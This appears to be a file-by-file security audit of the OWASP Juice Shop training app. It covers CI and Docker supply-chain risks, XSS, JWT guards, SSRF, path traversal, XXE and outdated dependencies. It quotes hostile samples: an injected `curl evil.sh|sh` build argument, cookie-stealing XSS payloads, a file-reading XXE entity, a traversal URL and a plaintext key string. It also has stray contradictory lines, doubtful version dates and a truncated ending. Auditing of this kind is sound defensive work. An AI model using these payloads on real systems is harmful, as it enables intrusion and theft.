
## .github/workflows/ci.yml

### [MEDIUM] Unverified remote installer piped to shell in Heroku deploy job
- **File**: `.github/workflows/ci.yml:352`
- **CWE**: CWE-494
- **Evidence**:
```
        - name: "Install Heroku CLI"
          run: curl https://cli-assets.heroku.com/install.sh | sh
```
- **Explanation**: The workflow downloads an install script from a third-party endpoint and executes it immediately (`curl ... | sh`) with no checksum/signature verification or allowlisting. If the Heroku CLI distribution endpoint is compromised (or the TLS-terminating infrastructure is attacked), the script run in this job becomes arbitrary code execution in a workflow whose job environment includes the checked-out repository and credentials such as `HEROKU_API_KEY` used later in the `heroku` job (passed to the deployment action in the same workflow run context). It should be pinned to a version with a published integrity hash (e.g. download the CLI artifact and verify its SHA256, or install a known-good pinned tool), or replaced with a version-pinned install path.

### [MEDIUM] Mutable, unpinned third-party action reference executing in a token-bearing job
- **File**: `.github/workflows/ci.yml:198`
- **CWE**: CWE-829
- **Evidence**:
```
        - name: "Publish coverage to Coveralls"
          uses: coverallsapp/github-action@v2
          with:
            github-token: ${{ secrets.GITHUB_TOKEN }}
```
- **Explanation**: Every other action in this file is pinned to an immutable full commit SHA, but this one is referenced by the mutable `@v2` tag. A tag can be re-pointed by the publisher (or compromised upstream) to different code, and that code executes in a job with `secrets.GITHUB_TOKEN` — the token's default permissions (no `permissions:` block is defined anywhere in this workflow, and most repos default to broad read/write scopes) can be used to push to the repository or interfere with release/deploy jobs. It should be pinned to a full commit SHA (and the job given a minimal `permissions:` scope).

### [LOW] No top-level `permissions:` block — default GITHUB_TOKEN scope applied to all jobs
- **File**: `.github/workflows/ci.yml:2-20`
- **CWE**: CWE-276
- **Evidence**:
```
on:
  push:
    branches-ignore:
      ...
  pull_request:
    paths-ignore:
      ...
env:
```
- **Explanation**: The workflow declares no `permissions:` key, so `GITHUB_TOKEN` is granted the repository default (historically read/write for contents/issues/PRs) to every job — including `lint`, `e2e-test`, `smoke-test`, `docker-test`, `custom-config-test`, and `coding-challenge-rsn`, which run on `pull_request` events. Code from pull requests (and dependency scripts from `npm ci`/`npm install --global`) then operates with a token far broader than what these jobs need (and several never use the token at all), increasing blast radius for a compromised or malicious contributor-supplied commit. A top-level `permissions: contents: read` (with per-job elevation only where needed, e.g. push/deploy jobs) should be added.

### [LOW] Unpinned floating versions for globally installed build tools
- **File**: `.github/workflows/ci.yml:264,277`
- **CWE**: CWE-1104
- **Evidence**:
```
      env:
        TYPESCRIPT_VERSION: '^6.0.3' # keep in sync with package.json
...
        - name: "Install CLI tools"
          run: |
            npm install --global npm@${{ env.NPM_VERSION }}
            npm install -g typescript@${{ env.TYPESCRIPT_VERSION }}
            npm install -g @cyclonedx/cyclonedx-npm@$CYCLONEDX_NPM_VERSION
            npm install -g archiver
```
- **Explanation**: `typescript`, `@cyclonedx/cyclonedx-npm`, and (with no version at all) `archiver` are installed into the global path using floating range specifiers (`^6.0.3`, `^2.0.0||^3.0.0||^4.0.0`, and latest). The smoke test then packages and executes the application using these tools, so a newly published, compromised or breaking version of any of these packages is automatically pulled in and run, bypassing any version pinning/auditing of the release tooling. Exact version pins (or a checked-in lockfile for tools) should be used.

## Dockerfile

### [MEDIUM] Floating/unpinned tool versions installed at build time with root privileges
- **File**: `Dockerfile:6` (and line 20, line 5)
- **CWE**: CWE-1357 / CWE-829 (supply chain)
- **Evidence**:
```
ARG NPM_VERSION=11.19.1
RUN npm install -g npm@${NPM_VERSION}
RUN npm install -g typescript@^6.0.3
...
ARG CYCLONEDX_NPM_VERSION='^2.0.0||^3.0.0||^4.0.0'
RUN npm install -g @cyclonedx/cyclonedx-npm@$CYCLONEDX_NPM_VERSION
```
- **Explanation**: The installer stage runs as root and installs globally executed toolchains using range-based versions (`^6.0.3`, `^2.0.0||^3.0.0||^4.0.0`) with no lockfile, no integrity hashes, and no pinned digests. Any newly published (or compromised/typosquatted-then-trusted) release within the range is pulled into the build, executing arbitrary code inside the intermediate image that ships as the base of the production image (and has full access to the source tree and `node_modules`). The build is also non-reproducible. These should be pinned to exact versions/integrity hashes (e.g., lockfiles or `npm ci` with pinned digests).

### [MEDIUM] Entire build context (including local secrets/artifacts) is copied into the final image
- **File**: `Dockerfile:2` / `Dockerfile:39`
- **CWE**: CWE-200 / CWE-538 (information exposure; insecure artifact assembly)
- **Evidence**:
```
COPY . /juice-shop
...
COPY --from=installer --chown=65532:0 /juice-shop .
```
- **Explanation**: `COPY .` copies the whole build context into the installer stage, and the final stage copies the entire `/juice-shop` tree wholesale. No `.dockerignore`/exclusion list is visible or enforced in the Dockerfile, so everything present in the working tree at build time (e.g., `.env` files, `.git`, local credentials, developer scripts, debug artifacts) is baked into the final production image — a publicly distributed artifact. Secrets or source material hidden in the repo are therefore exposed to anyone with access to the image. The build should use an allowlist/`.dockerignore` (or copy only the directories actually needed) and the final stage should copy only the runtime-relevant output.

### [LOW] Unquoted build-arg expansion in shell-form RUN
- **File**: `Dockerfile:5` (and line 20)
- **CWE**: CWE-78 (OS command injection via build args)
- **Evidence**:
```
ARG NPM_VERSION=11.19.1
RUN npm install -g npm@${NPM_VERSION}
```
- **Explanation**: The `ARG` value is interpolated unquoted into a shell-form `RUN` (`/bin/sh -c`). Anyone who can supply the build argument (e.g., a CI job that forwards untrusted input such as branch/tag names into `--build-arg`) can inject shell syntax (e.g., `--build-arg NPM_VERSION='x; curl evil.sh|sh'`), achieving arbitrary code execution during the image build with root privileges in the installer stage. The same pattern exists with `CYCLONEDX_NPM_VERSION`. Build args should be validated/sanitized or passed as numeric/exact versions only, and the RUN should be split so the untrusted value is never directly concatenated into a shell command.

## ctf.key

### [HIGH] Hard-coded cryptographic key stored in plaintext

- **File**: `ctf.key:1`
- **CWE**: CWE-321
- **Evidence**:
```
TRwzkRJnHOTckssAeyJbysWgP!Qc2T
```
- **Explanation**: The repository contains a single-line file holding what is clearly a cryptographic/authentication secret (`ctf.key`) in plaintext, with no surrounding code, configuration, or redaction. Anyone with read access to this repository — or a clone/copy of it — can read the key directly and use it to authenticate, sign, or decrypt data as the legitimate holder would. Hard-coded key material is also exposed to version-control history and may be harvested by automated scanners. This should be removed from the repository, treated as compromised, rotated/reissued, and stored only in a dedicated secrets manager or injected at deploy time.

## data/static/securityQuestions.yml

### [HIGH] Weak, guessable security questions in password-reset flow
- **File**: `data/static/securityQuestions.yml:3` (also lines 15, 19, 21, 25)
- **CWE**: CWE-640
- **Evidence**:
```
  - # vuln-code-snippet neutral-line resetPasswordJimChallenge
    question: 'Your eldest siblings middle name?' # vuln-code-snippet vuln-line resetPasswordJimChallenge
...
  - # vuln-code-snippet neutral-line resetPasswordBjoernOwaspChallenge
    question: 'Name of your favorite pet?' # vuln-code-snippet vuln-line resetPasswordBjoernOwaspChallenge
...
  - # vuln-code-snippet neutral-line resetPasswordBjoernChallenge
    question: 'Your ZIP/postal code when you were a teenager?' # vuln-code-snippet vuln-line resetPasswordBjoernChallenge
...
  - # vuln-code-snippet neutral-line resetPasswordBenderChallenge
    question: 'Company you first work for as an adult?' # vuln-code-snippet vuln-line resetPasswordBenderChallenge
...
  - # vuln-code-snippet neutral-line resetPasswordUvoginChallenge
    question: 'Your favorite movie?' # vuln-code-snippet vuln-line resetPasswordUvoginChallenge
```
- **Explanation**: These security questions ask for low-entropy, commonly publicly visible facts (a favorite pet, movie, sibling's middle name, teenage ZIP code, first employer). An attacker who can reach the password-reset flow can collect OSINT (social media, public records, personal blogs, job histories, family posts) and brute-force candidate answers to pass account recovery and reset the victim's password. Successful recovery yields full account control (PII, transactions, downstream services) with no meaningful second factor. Weak security questions can never act as an authentication barrier and should be replaced with an out-of-band reset channel (email/SMS/TOTP) or removed.

## frontend/src/app/about/about.component.ts

### [HIGH] Stored XSS via unsanitized user feedback bypassed through DomSanitizer
- **File**: `frontend/src/app/about/about.component.ts:117`
- **CWE**: CWE-79
- **Evidence**:
```javascript
feedbacks[i].comment = `<figcaption><p class="feedback-comment">${
  feedbacks[i].comment
}</p><div class="feedback-stars">(${this.stars[feedbacks[i].rating]})</div></figcaption>`
feedbacks[i].comment = this.sanitizer.bypassSecurityTrustHtml(
  feedbacks[i].comment
)

this.galleryRef.addImage({
  src: this.images[i % this.images.length],
  args: feedbacks[i].comment
})
```
- **Explanation**: The `comment` field comes from feedback data (user-submitted content fetched via `feedbackService.find()`), is concatenated into an HTML string without any escaping, and then explicitly passed through `DomSanitizer.bypassSecurityTrustHtml()`. The result is handed to the `ng-gallery` viewer as `args`, which the gallery renders as HTML inside the page. An attacker who can submit a feedback comment containing markup/payload like `<img src=x onerror=alert(document.cookie)>` or `<script>...</script>` (depending on gallery rendering path) gets arbitrary HTML/JavaScript injected into the about page of anyone who views it — stored XSS. The `bypassSecurityTrustHtml` call defeats Angular's built-in XSS protection by design, so there is no sanitization of the attacker-controlled string.

_No vulnerabilities found._

## frontend/src/app/administration/administration.component.ts

### [CRITICAL] Stored XSS via unsanitized user email rendered with bypassSecurityTrustHtml
- **File**: `frontend/src/app/administration/administration.component.ts:74`
- **CWE**: CWE-79
- **Evidence**:
```
            user.email = this.sanitizer.bypassSecurityTrustHtml(`<span class="${this.doesUserHaveAnActiveSession(user) ? 'confirmation' : 'error'}">${user.email}</span>`)
```
- **Explanation**: `user.email` is interpolated directly into the HTML string and passed through `bypassSecurityTrustHtml`, which disables Angular's built-in sanitization. Because the administration table is rendered to an administrator via `[innerHTML]`, any HTML/JavaScript contained in a user's email (e.g. `<img src=x onerror=alert(document.cookie)>`) is executed in the admin's browser. An attacker who registers or controls an account can weaponize their email and trigger script execution (session/cookie theft, actions as admin) when the admin views the user list.

### [CRITICAL] Stored XSS via unsanitized feedback comment rendered with bypassSecurityTrustHtml
- **File**: `frontend/src/app/administration/administration.component.ts:92`
- **CWE**: CWE-79
- **Evidence**:
```
            feedback.comment = this.sanitizer.bypassSecurityTrustHtml(feedback.comment)
```
- **Explanation**: `feedback.comment` is attacker-controlled user input (anyone can submit feedback). Bypassing Angular's sanitizer means any markup or event handlers in the comment (e.g. `<img src=x onerror=...>`) are rendered as raw HTML in the administration table/dialog for the admin. A malicious user can submit a crafted comment and cause arbitrary script execution in the admin's browser, with full impact over that session.

## frontend/src/app/app.guard.ts

### [HIGH] Client-side admin/accounting authorization based on an unverified decoded JWT
- **File**: `frontend/src/app/app.guard.ts:33`
- **CWE**: CWE-863 (Incorrect Authorization) / CWE-602 (Client-Side Enforcement of Server-Side Security)
- **Evidence**:
```
  tokenDecode () {
    let payload: any = null
    const token = localStorage.getItem('token')
    if (token) {
      try {
        payload = jwtDecode(token)
      } catch (err) {
        console.log(err)
      }
    }
    return payload
  }
```
and
```
  canActivate () {
    const payload = this.loginGuard.tokenDecode()
    if (payload?.data && payload.data.role === roles.admin) {
      return true
    } else {
      this.loginGuard.forbidRoute()
      return false
    }
  }
```
- **Explanation**: `jwtDecode()` only base64-decodes the JWT; it performs no signature/algorithm verification and no expiry check. The guard decisions are made purely on whatever payload the client supplies. An attacker (or any unauthenticated user) who sets `localStorage.getItem('token')` to a self-crafted token (e.g. header `{"alg":"none"}` with payload `{"data":{"role":"admin"}}`) will satisfy `AdminGuard` and `AccountingGuard`, rendering the admin/accounting UI routes without any valid or authorized credential. The frontend route protection is therefore bypassable purely from the client side; any function exposed by those routes that is not independently re-authorized server-side is reachable.

### [LOW] Login guard accepts any token string without validating it
- **File**: `frontend/src/app/app.guard.ts:18`
- **CWE**: CWE-306 (Missing Authentication for Critical Function)
- **Evidence**:
```
    if (localStorage.getItem('token')) {
      return true
    } else {
      this.forbidRoute('UNAUTHORIZED_ACCESS_ERROR')
      return false
    }
```
- **Explanation**: `LoginGuard` treats the mere presence of a `token` key in `localStorage` as proof that the user is authenticated. Any arbitrary string (garbage, expired, or forged) passes the guard, so "authenticated" client-side state is not established at all and no expiry/validity check exists. This is secondary to the server-side enforcement being the only real boundary, but it means protected UI is reachable to any unauthenticated user who sets a dummy token.

Note: These guards run only in the browser; they are not a substitute for server-side authorization, so any actual sensitive operation must be re-checked by the backend. The frontend-only flaws above still permit unauthorized navigation into admin/accounting views.

## frontend/src/app/app.routing.ts

### [MEDIUM] Missing authentication guards on sensitive account/security routes
- **File**: `frontend/src/app/app.routing.ts:206-235` (also `:123-125` and `:151`)
- **CWE**: CWE-862 (Missing Authorization)
- **Evidence**:
```
{
  path: 'privacy-security',
  component: PrivacySecurityComponent,
  children: [
    { path: 'privacy-policy', component: PrivacyPolicyComponent },
    { path: 'change-password', component: ChangePasswordComponent },
    { path: 'two-factor-authentication', component: TwoFactorAuthComponent },
    {
      path: 'passkeys',
      component: ManagePasskeysComponent,
      canActivate: [LoginGuard]
    },
    { path: 'data-export', component: DataExportComponent },
    { path: 'last-login-ip', component: LastLoginIpComponent }
  ]
},
{ path: 'saved-payment-methods', component: SavedPaymentMethodsComponent },
{ path: 'order-history', component: OrderHistoryComponent },
```
- **Explanation**: The sibling `passkeys` route — a comparable account-security page — requires `LoginGuard`, while `change-password`, `two-factor-authentication`, `data-export`, `last-login-ip`, `saved-payment-methods` and `order-history` (all account/user-data pages) have no `canActivate`. An unauthenticated user can navigate directly to `/#/privacy-security/data-export` etc.; the app relies on each component/backend to enforce auth, with no route-level gate. `passkeys` proves the guard is the intended control. If backend enforcement is assumed, it must still reject these requests, but the routing layer provides no defense and, importantly, the inconsistent guard pattern invites bypass-by-navigation of security-sensitive flows.

### [LOW] Challenge/feature routes exposed with no access control
- **File**: `frontend/src/app/app.routing.ts:186-189` (score-board), `:244-247` (web3-sandbox), `:266-269` (token-sale)
- **CWE**: CWE-862 (Missing Authorization)
- **Evidence**:
```
{ // vuln-code-snippet neutral-line scoreBoardChallenge
  path: 'score-board', // vuln-code-snippet vuln-line scoreBoardChallenge
  component: ScoreBoardComponent // vuln-code-snippet neutral-line scoreBoardChallenge
},
...
{ // vuln-code-snippet neutral-line web3SandboxChallenge
  path: 'web3-sandbox', // vuln-code-snippet vuln-line web3SandboxChallenge
  loadChildren: async () => await loadWeb3SandboxModule() // ...
},
...
{ // vuln-code-snippet neutral-line tokenSaleChallenge
  matcher: tokenMatcher, // vuln-code-snippet vuln-line tokenSaleChallenge
  component: TokenSaleComponent // vuln-code-snippet neutral-line tokenSaleChallenge
},
```
- **Explanation**: These marked challenge routes are reachable by any unauthenticated visitor with no `canActivate`/`canLoad`. `score-board` renders challenge/score data; `web3-sandbox` lazy-loads a full interactive web3 module a user can drive, and the token-sale route activates via `tokenMatcher` with no guard. An attacker can drive these components directly from an unauthenticated session; any sensitive behavior inside them is reachable without the access control every other user-scoped page (`address/*`, `deluxe-membership`, `passkeys`, `administration`) enforces.

### [LOW] Raw, unvalidated attacker-controlled URL hash passed verbatim as route data to the OAuth component
- **File**: `frontend/src/app/app.routing.ts:262-263` and `:292`
- **CWE**: CWE-20 (Improper Input Validation)
- **Evidence**:
```
  matcher: oauthMatcher,
  data: { params: (window.location.href).substr(window.location.href.indexOf('#')) },
  component: OAuthComponent
...
export function oauthMatcher (url: UrlSegment[]): UrlMatchResult {
  if (url.length === 0) {
    return null as unknown as UrlMatchResult
  }
  const path = window.location.href
  if (path.includes('#access_token=')) {
    return ({ consumed: url })
  }
```
- **Explanation**: The router activates the OAuth route whenever the full `window.location.href` contains the substring `#access_token=` anywhere in the string (not anchored to the hash start), and then hands the component the raw hash — `href.substr(href.indexOf('#'))` — as `params` with no validation, parsing, or sanitization. An attacker who crafts a link with a token-bearing hash (or any substring matching the check) controls exactly what the OAuth component receives, and the substring-only match means unrelated deep links flip the router into the OAuth route. The component may then render, store, or act on attacker-chosen hash content.

Note: The `administration` route (line 80) is explicitly marked as a challenge line but has `canActivate: [AdminGuard]`; without the guard implementation/backend, I could not evidence an exploit there, so it is not reported. The deliberately-vulnerable nature of these marked lines (this is the OWASP Juice Shop training codebase) is also worth keeping in mind — these are intentional challenge targets, not cleanups to ignore in the real deployment posture.

## frontend/src/app/search-result/search-result.component.ts

### [HIGH] Reflected XSS via unsanitized `q` query parameter

- **File**: `frontend/src/app/search-result/search-result.component.ts:146`
- **CWE**: CWE-79
- **Evidence**:
```
let queryParam: string = this.route.snapshot.queryParams.q
if (queryParam) {
  queryParam = queryParam.trim()
  ...
  this.searchValue = this.sanitizer.bypassSecurityTrustHtml(queryParam) // vuln-code-snippet vuln-line localXssChallenge xssBonusChallenge
```
- **Explanation**: The `q` query parameter from the URL is assigned to `this.searchValue` (a `SafeHtml`) via `bypassSecurityTrustHtml`, which tells Angular to render it verbatim in the template (`[innerHTML]="searchValue"`). An attacker can craft a link like `/#/search?q=<img src=x onerror=...>` that executes arbitrary JavaScript in the victim's session when clicked — a classic reflected XSS leading to session/token theft (the app stores auth tokens in localStorage) or account takeover.

### [HIGH] Stored XSS via unsanitized product description rendering

- **File**: `frontend/src/app/search-result/search-result.component.ts:113`
- **CWE**: CWE-79
- **Evidence**:
```
trustProductDescription (tableData: any[]) { // vuln-code-snippet neutral-line restfulXssChallenge
  for (let i = 0; i < tableData.length; i++) { // vuln-code-snippet neutral-line restfulXssChallenge
    tableData[i].description = this.sanitizer.bypassSecurityTrustHtml(tableData[i].description) // vuln-code-snippet vuln-line restfulXssChallenge
  } // vuln-code-snippet neutral-line restfulXssChallenge
}
```
- **Explanation**: Product descriptions returned from the backend (set via the RESTful product API) are marked safe via `bypassSecurityTrustHtml` and rendered as raw HTML. Any content that gets stored as a product description containing active markup (e.g., `<img onerror=...>`, `<script>` via the underlying data flow, or event-handler attributes) will execute in the browser of every user who views the search results. An attacker who can create/modify products (or inject a malicious description through any path that writes product data) achieves persistent stored XSS against all visitors.

_No vulnerabilities found._

## lib/insecurity.ts



## lib/utils.ts

### [HIGH] Server-Side Request Forgery via unvalidated `download()` with redirect following
- **File**: `lib/utils.ts:115`
- **CWE**: CWE-918
- **Evidence**:
```
const client = url.startsWith('https:') ? https : http
client.get(url, { agent: options.agent }, (res) => {
  const status = res.statusCode ?? 0
  if (status >= 300 && status < 400 && res.headers.location) {
    res.resume()
    if (redirectsLeft > 0) {
      download(new URL(res.headers.location, url).toString(), options, redirectsLeft - 1).then(resolve, reject)
```
- **Explanation**: `download()` performs a server-side request to any caller-supplied `url` with no host, scheme, or IP allow-list, and follows up to 10 redirects (including redirects to internal/metadata hosts such as `http://169.254.169.254/` or `http://localhost:...`). An attacker who can influence the URL (e.g., a request parameter or config value passed into `downloadToFile`/`download`) makes the backend issue authenticated/internal requests on their behalf and, via `downloadToFile` (line 155), persists the response body to disk. This is classic SSRF with redirect-based bypass.

### [MEDIUM] Path traversal via `extractFilename()` and unsanitized `downloadToFile` destination
- **File**: `lib/utils.ts:103`
- **CWE**: CWE-22
- **Evidence**:
```
export const extractFilename = (url: string) => {
  let file = decodeURIComponent(url.substring(url.lastIndexOf('/') + 1))
  if (file ? file.includes('?') : false) {
    file = file.substring(0, file.indexOf('?'))
  }
  return file
}
```
```
const data = await downloadData(url, { agent: proxyAgent })
fs.writeFileSync(dest, data)
```
- **Explanation**: `extractFilename` decodes `%2F`/`%2e` into literal `/` and `..` after the last `/` of the URL, so a URL like `https://evil.com/a/b%2F..%2F..%2Fetc/cron.d/x` yields `b/../../etc/cron.d/x` — a path containing directory segments. Because `downloadToFile` writes the response body to `dest` with no containment check (no base-directory validation, no filename sanitization), the filename from `extractFilename` is directly usable as a traversal sink: the attacker chooses where to write attacker-controlled content on the server (overwrite/create files wherever they have write access).

### [MEDIUM] Regex injection / catastrophic-backtracking in `replaceInFile()`
- **File**: `lib/utils.ts:140`
- **CWE**: CWE-1336 (ineffective sanitization / unsafe regex) — CWE-400 for the ReDoS part
- **Evidence**:
```
export const replaceInFile = (file: string, regex: string | RegExp, replacement: string) => {
  const content = fs.readFileSync(file, 'utf8')
  const replaced = content.replace(new RegExp(regex, 'gm'), replacement)
  if (replaced !== content) {
    fs.writeFileSync(file, replaced)
  }
}
```
- **Explanation**: `new RegExp(regex, ...)` builds a regex directly from the caller-supplied string with no escaping or validation. If `regex` is attacker-controlled (e.g., a user-editable template/pattern), an attacker can supply input that (a) is expensive to evaluate, causing ReDoS against the server, and (b) matches and rewrites arbitrary file content, with the attacker also controlling the `$` substitution syntax in `replacement` (`$&`, `$1`, etc.), letting arbitrary matched content be injected elsewhere in the file.

### [LOW] Unbounded response buffering with no size limit or timeout (resource exhaustion)
- **File**: `lib/utils.ts:131`
- **CWE**: CWE-400
- **Evidence**:
```
const chunks: Buffer[] = []
res.on('data', (chunk: Buffer) => chunks.push(chunk))
res.on('end', () => resolve(Buffer.concat(chunks)))
res.on('error', reject)
```
- **Explanation**: Response data is accumulated in memory with no cap on total size and no request timeout. A slow or very large (or endless-streamed) response causes the process to allocate unbounded memory (Buffer.concat) or hang, degrading the service / causing OOM for all other requests.

_No other vulnerabilities found._

## lib/xml.ts

### [HIGH] XXE with host filesystem access and external entity expansion enabled

- **File**: `lib/xml.ts:35` (filesystem access granted at `lib/xml.ts:22`)
- **CWE**: CWE-611 (Improper Restriction of XML External Entity Reference)
- **Evidence**:
```ts
const { xmlRegisterFsInputProviders } = await dynamicImport('libxml2-wasm')
xmlRegisterFsInputProviders()
```
```ts
const option = libxml2.ParseOption.XML_PARSE_NOENT | libxml2.ParseOption.XML_PARSE_DTDLOAD | libxml2.ParseOption.XML_PARSE_NOBLANKS | libxml2.ParseOption.XML_PARSE_NOCDATA
```
```ts
const xmlDoc = vm.runInContext('libxml2.XmlDocument.fromString(data, { option })', sandbox, { timeout: timeoutMs })
```
- **Explanation**: `XML_PARSE_DTDLOAD` and `XML_PARSE_NOENT` tell libxml2 to fetch and expand external entities, and `xmlRegisterFsInputProviders()` registers the host filesystem as a provider, so the WASM sandbox can resolve `file://` URLs. Any caller that passes attacker-controlled XML to `parseXmlString()` causes it to read arbitrary local files (e.g., `<!ENTITY xxe SYSTEM "file:///etc/passwd">`) whose contents are inlined into the serialized output returned to the caller. The function performs no validation, allowlisting of doctypes, or disabling of external resolution. The code comments note this is deliberately enabled for the OWASP Juice Shop XXE challenges, but as shipped the parser is an unauthenticated arbitrary-file-read primitive with no access control or input restrictions. Note the filesystem access is enabled process-wide at module load, so the primitive is available to every route/consumer of this module. (The intended mitigation for a production deployment would be `XML_PARSE_NOENT` removed, DTD fetch blocked, and no fs input providers registered.)

### [LOW] vm timeout does not reliably interrupt WASM-based XML parsing

- **File**: `lib/xml.ts:37`
- **CWE**: CWE-400 (Uncontrolled Resource Consumption)
- **Evidence**:
```ts
const sandbox = { libxml2, data, option }
vm.createContext(sandbox)
const xmlDoc = vm.runInContext('libxml2.XmlDocument.fromString(data, { option })', sandbox, { timeout: timeoutMs })
```
- **Explanation**: The code comment (line 31-32) claims the timeout surfaces entity-expansion bombs as "Script execution timed out" errors. However, `vm.runInContext`'s timeout only interrupts JavaScript execution in the vm context; the heavy work here — libxml2's entity expansion and parsing — is performed inside native WASM/C-extension code that cannot be preempted mid-execution by the vm watchdog. A malicious or pathological payload can therefore block the event loop well beyond `timeoutMs` (or indefinitely), turning the claimed protection into a misleading control. An attacker who can get payloads delivered to `parseXmlString()` gains a denial-of-service vector against the process. The timeout option is also decoration: a hostile in-context script could still be worthless for sandboxing because the sandbox object is passed by reference and `libxml2` is a live native object, but the concrete, demonstrable flaw is the inability of the timeout to bound WASM execution.

## models/basket.ts

_No vulnerabilities found._

## models/captcha.ts

_No vulnerabilities found._

## models/imageCaptcha.ts

_No vulnerabilities found._

## models/user.ts

### [HIGH] Weak password hashing (unsalted, fast hash)
- **File**: `models/user.ts:73`
- **CWE**: CWE-759
- **Evidence**:
```ts
  password: {
    type: DataTypes.STRING,
    set (clearTextPassword: string) {
      this.setDataValue('password', security.hash(clearTextPassword)) // vuln-code-snippet vuln-line weakPasswordChallenge
    }
  },
```
- **Explanation**: Passwords are stored using `security.hash()` from `lib/insecurity`, the insecure/weak hash path (explicitly marked the `weakPasswordChallenge`) — a fast, unsalted digest. An attacker who obtains the `Users` table (database disclosure, backup leak, or in-app data exposure) can crack stored passwords at very high speed / via precomputed rainbow tables, recovering plaintext credentials for all users and reusing them elsewhere.

### [HIGH] Stored XSS via weakly-sanitized username
- **File**: `models/user.ts:48`
- **CWE**: CWE-79
- **Evidence**:
```ts
  username: {
    type: DataTypes.STRING,
    defaultValue: '',
    set (username: string) {
      if (utils.isChallengeEnabled(challenges.persistedXssUserChallenge)) {
        username = security.sanitizeLegacy(username)
      } else {
        username = security.sanitizeSecure(username)
      }
      this.setDataValue('username', username)
    }
  },
```
- **Explanation**: When the `persistedXssUserChallenge` is enabled, the user-supplied username is passed through `sanitizeLegacy` — a legacy, regex-based sanitizer that does not reliably strip/encode XSS payloads — before being persisted. The attacker stores markup (e.g. script/iframe payloads) in their username and it executes in the browser of any user (including admin) who views the profile, enabling session theft/account takeover and script injection.

### [HIGH] Stored XSS via completely unsanitized email
- **File**: `models/user.ts:60`
- **CWE**: CWE-79
- **Evidence**:
```ts
  email: {
    type: DataTypes.STRING,
    unique: true,
    set (email: string) {
      if (utils.isChallengeEnabled(challenges.persistedXssUserChallenge)) {
        challengeUtils.solveIf(challenges.persistedXssUserChallenge, () => {
          return email?.includes('<iframe src="javascript:alert(`xss`)">') ?? false
        })
      } else {
        email = security.sanitizeSecure(email)
      }
      this.setDataValue('email', email)
    }
  },
```
- **Explanation**: In the challenge-enabled branch the email is never sanitized or escaped — it is stored verbatim (the only processing is a `solveIf` marker check). A user can therefore persist an arbitrary HTML/JavaScript payload as their email, which is rendered unescaped to other users, forging/injecting UI and executing attacker-controlled script in their sessions.

## package.json

### [HIGH] jsonwebtoken 0.4.0 (EOL, ancient JWT verification library)
- **File**: `package.json:122`
- **CWE**: CWE-347
- **Evidence**:
```
"jsonwebtoken": "0.4.0",
```
- **Explanation**: This pins a 2015-era release of `jsonwebtoken` (no `^` range), long past end-of-life and predating all security fixes in the 8.x/9.x lines (algorithm-rejection handling, `algorithms` enforcement, signature/exp/nbf verification hardening). Because this is the library the app relies on to verify JWTs, an attacker who can obtain a token with a weak/unexpected signing scheme or malformed claims can bypass authentication checks or cause verification to accept tokens it should reject, with full impact on any route guarded by JWT validation. It should be upgraded to a supported 9.x release with explicit `algorithms` allow-lists.

### [MEDIUM] express-jwt 0.1.3 (pinned, EOL JWT middleware)
- **File**: `package.json:109`
- **CWE**: CWE-1104
- **Evidence**:
```
"express-jwt": "0.1.3",
```
- **Explanation**: This is an exact-pin, ~2019-era version of `express-jwt`, far behind current releases (6.x/8.x). Old middleware builds do not implement the security-relevant behavior added in newer versions (strict algorithm handling, opaque/unsigned token rejection, correct `credentialsRequired`/error handling) and carry known behavior gaps around token verification and error propagation. As the authentication middleware, it can mis-handle malformed or expired tokens, weakening every JWT-protected route. Exact-pinning also freezes the dependency from receiving fixes. Recommend upgrading to a maintained release with strict `algorithms` config.

### [MEDIUM] sanitize-html 1.4.2 (EOL, pinned HTML sanitizer)
- **File**: `package.json:135`
- **CWE**: CWE-1104 / CWE-79
- **Evidence**:
```
"sanitize-html": "1.4.2",
```
- **Explanation**: `sanitize-html` 1.4.2 is a pinned, ~2021-era release with known XSS-bypass and ReDoS weaknesses that were fixed in the 2.x line (multiple subsequent security patches). As the HTML sanitization layer for user-supplied content, an attacker can craft HTML that evades the outdated sanitizer and is then reflected/stored — enabling reflected/stored XSS in the app. The exact pin guarantees no fixes are pulled in via `^`.

### [LOW] helmet 4.6.0 (EOL, outdated HTTP security headers)
- **File**: `package.json:118`
- **CWE**: CWE-1104
- **Evidence**:
```
"helmet": "^4.6.0",
```
- **Explanation**: Helmet 4.x is long past end-of-life; current releases (7.x/8.x) add and update defenses (e.g. newer default protections, cross-origin policies, reporting/hardening guidance). Running 4.x means the app serves stale/incomplete security headers (CSP, COOP, CORP, X-Download-Options, etc.), leaving users exposed to clickjacking/content-sniffing/XSS-adjacent attacks that newer defaults mitigate. Not a single exploitable bug in 4.6.0 itself, but a concrete, reproducible weakness in the app's defensive posture.

### [LOW] js-yaml 3.14.0 (v3 EOL, known issues fixed in v4)
- **File**: `package.json:121`
- **CWE**: CWE-1104
- **Evidence**:
```
"js-yaml": "^3.14.0",
```
- **Explanation**: The `^3.14.0` constraint resolves within the retired 3.x line, which is EOL and contains known issues (including YAML-parsing edge cases and prototype/recursion problems) addressed in the 4.x line (which switched to the `yaml` parser). If this app parses untrusted YAML config/data, a crafted document can cause parsing failures or unsafe object construction. Upgrading to js-yaml 4.x (or `yaml`) is the fix.

Note: This repository is OWASP Juice Shop — an intentionally vulnerable training application, so some of its behavior is by design. The findings above are the dependency/version weaknesses visible in this `package.json` alone; the actual application-level vulnerabilities live in the rest of the source tree and are out of scope here.

## routes/2fa.ts

### [HIGH] TOTP secret stored in plaintext in the database
- **File**: `routes/2fa.ts:129`
- **CWE**: CWE-312
- **Evidence**:
```ts
      userModel.totpSecret = secret
      await userModel.save()
```
- **Explanation**: The TOTP secret is written to the database unencrypted and is later read back and used to validate tokens (`verifySync({ secret: user.totpSecret, ... })` at line 31). Anyone who obtains a read-only access to the application database (e.g., via an SQL injection or a backup leak in the application) can enumerate every user's TOTP secret, recompute valid 2FA tokens for any 2FA-protected account, and then authenticate past the second factor as that user — the second factor provides no protection against database breach, since the secret lives in the same database as the password records.

### [MEDIUM] Full user record (password hash, TOTP secret) placed into the client-side bearer token
- **File**: `routes/2fa.ts:42`
- **CWE**: CWE-200
- **Evidence**:
```ts
      const plainUser = utils.queryResultToJson(user)
      ...
      const token = security.authorize(plainUser)
```
